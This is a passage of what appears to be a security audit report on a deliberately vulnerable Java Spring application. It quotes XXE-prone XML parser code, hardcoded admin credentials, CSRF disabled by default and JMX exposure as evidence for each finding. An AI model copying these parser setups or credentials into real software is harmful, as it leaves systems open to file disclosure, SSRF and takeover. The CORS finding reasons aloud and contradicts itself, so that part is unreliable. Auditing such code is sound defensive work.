- **Explanation**: The `SAXParserFactory` is created with default settings, which typically enable DTD processing and external entity resolution. Parsing untrusted XML with this parser allows XXE attacks, leading to information disclosure or SSRF.

### [CRITICAL] XML External Entity (XXE) Injection in Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```java
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: The Apache Commons Digester is used to parse XML input without disabling external entities. This exposes the application to XXE vulnerabilities, allowing attackers to access local files or internal services.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is instantiated with default settings, which allow DTD processing and external entity resolution. The parsed XML content is then iterated and returned in the response (lines 245-255), potentially leaking the content of external entities (e.g., file contents) directly to the attacker.

### [CRITICAL] XML External Entity (XXE) Injection via XInclude
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The `DocumentBuilderFactory` is configured to support XInclude (`setXIncludeAware(true)`) but does not disable external entity resolution or DTD processing. XInclude can be used to include external resources, effectively enabling XXE attacks similar to standard external entity injection.

### [CRITICAL] XML External Entity (XXE) Injection in XMLReader via SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```java
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from a default `SAXParserFactory` is used to parse user input. Since the factory is not configured to disable external entities, this endpoint is vulnerable to XXE attacks.

### [CRITICAL] XML External Entity (XXE) Injection in DocumentHelper
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```java
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` uses the default dom4j configuration. If the version of dom4j is older than 2.1.1 (as hinted by the comment), it is vulnerable to XXE. Even in newer versions, relying on default parsing without explicit security configuration is risky if the library behavior changes or if the version is not strictly controlled. The code explicitly labels this as "vuln code".

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection via Unsafe XML Parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java`:46
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The application uses `XSSFWorkbook` to parse an uploaded `.xlsx` file. Older versions of Apache POI (specifically those prior to 3.15, as noted in the code comments) are vulnerable to XML External Entity (XXE) attacks when parsing OOXML files. An attacker can upload a malicious `.xlsx` file containing crafted XML entities in the internal XML parts (e.g., `[Content_Types].xml` or `xl/workbook.xml`). When the server parses this file, it may resolve external entities, leading to Server-Side Request Forgery (SSRF), disclosure of sensitive files from the server's filesystem, or Denial of Service (DoS) via entity expansion.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via Vulnerable Dependency
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java`:36
- **CWE**: CWE-611
- **Evidence**:
```java
        StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The application uses the `com.monitorjbl.xlsx.StreamingReader` library to parse uploaded XLSX files. Older versions of this library (prior to 2.1.0) are vulnerable to XML External Entity (XXE) injection because they do not disable external entity processing when parsing the underlying XML files within the XLSX archive (such as `xl/workbook.xml`). An attacker can upload a malicious XLSX file containing crafted XML with external entity references. This can lead to Server-Side Request Forgery (SSRF), reading of local files, or Denial of Service (DoS). The code comment explicitly notes that the fix is to update the library, confirming the vulnerability exists in the current dependency version.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [CRITICAL] Hardcoded Credentials
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
                  .withUser("joychou").password("joychou123").roles("USER").and()
                  .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: The application uses hardcoded credentials for user accounts (`joychou` and `admin`) directly in the source code. This allows anyone with access to the source code or decompiled binaries to authenticate as these users, including the admin user, leading to complete application compromise. Additionally, the passwords are weak and stored in plaintext (or hashed with a default weak encoder if not configured otherwise, but the source is the primary issue).

### [HIGH] Insecure CORS Configuration
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:97`
- **CWE**: CWE-942
- **Evidence**:
```java
          allowOrigins.add("joychou.org");
```
- **Explanation**: The CORS configuration allows the origin `joychou.org`. In many CORS implementations, if the scheme (http/https) is not specified, it might be interpreted loosely or default to allowing both, or more critically, if the browser sends `Origin: http://joychou.org` or `https://joychou.org`, it might match depending on the specific Spring Security version's matching logic. However, the more significant issue is often that `joychou.org` might be a domain the attacker can control subdomains of, or if the matching is prefix-based (which `setAllowedOrigins` usually isn't, it's exact match), but here the risk is that `joychou.org` is allowed with `setAllowCredentials(true)`. If an attacker can host content on `joychou.org` (e.g., via XSS on a subdomain or if they own the domain), they can make authenticated requests. More importantly, if the intent was to allow a specific subdomain, using the root domain might be too broad. But the critical flaw is often mixing `allowCredentials(true)` with origins that might be susceptible to subdomain takeover or if the origin matching is not strict. In this specific case, `joychou.org` is an exact match. However, a common vulnerability pattern is allowing `*` or overly broad origins. Here, `joychou.org` is specific. Let's look closer. `setAllowedOrigins` expects exact matches. If the request comes from `http://joychou.org`, it matches. If the site is served over HTTPS, and the attacker is on `http://joychou.org` (if it exists), they can send requests. If `joychou.org` is not controlled by the developer, this is a risk. If it is controlled, it's fine. However, a more concrete issue is that `joychou.org` is added without a scheme. Spring's `CorsConfiguration` typically requires full origins (scheme + host). If `joychou.org` is treated as `*://joychou.org` or just `joychou.org`, it might not match `https://joychou.org` correctly or might be interpreted as a wildcard in some contexts. But the most standard interpretation is that it's an invalid or overly permissive configuration if it allows both HTTP and HTTPS or if the domain is not strictly validated. Given `allowCredentials(true)`, this is a high risk if the origin validation is flawed.

### [MEDIUM] CSRF Protection Disabled by Default
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:32`
- **CWE**: CWE-352
- **Evidence**:
```java
    @Value("${joychou.security.csrf.enabled}")
    private Boolean csrfEnabled = false;
```
- **Explanation**: The CSRF protection is disabled by default (`csrfEnabled = false`). If the configuration property `joychou.security.csrf.enabled` is not explicitly set to `true` in the application properties, the application will be vulnerable to Cross-Site Request Forgery (CSRF) attacks. An attacker could trick a logged-in user into performing unwanted actions (like changing their email or password) via a malicious link or form.

## src/main/resources/logback-online.xml

### [MEDIUM] JMX Configuration Exposure
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16 (Configuration)
- **Evidence**:
```xml
<jmxConfigurator/>
```
- **Explanation**: The `<jmxConfigurator/>` element enables JMX-based configuration of Logback. If the application's JMX port is exposed to the network (which is common in misconfigured environments or cloud deployments) and lacks proper authentication/authorization, an attacker can connect to the JMX interface and dynamically modify logging configurations. This could allow an attacker to disable logging (to hide malicious activity), enable verbose logging (to cause Denial of Service via disk exhaustion or performance degradation), or potentially exploit other Logback features if combined with other vulnerabilities. It is generally recommended to disable JMX configurators in production environments unless strictly necessary and properly secured.
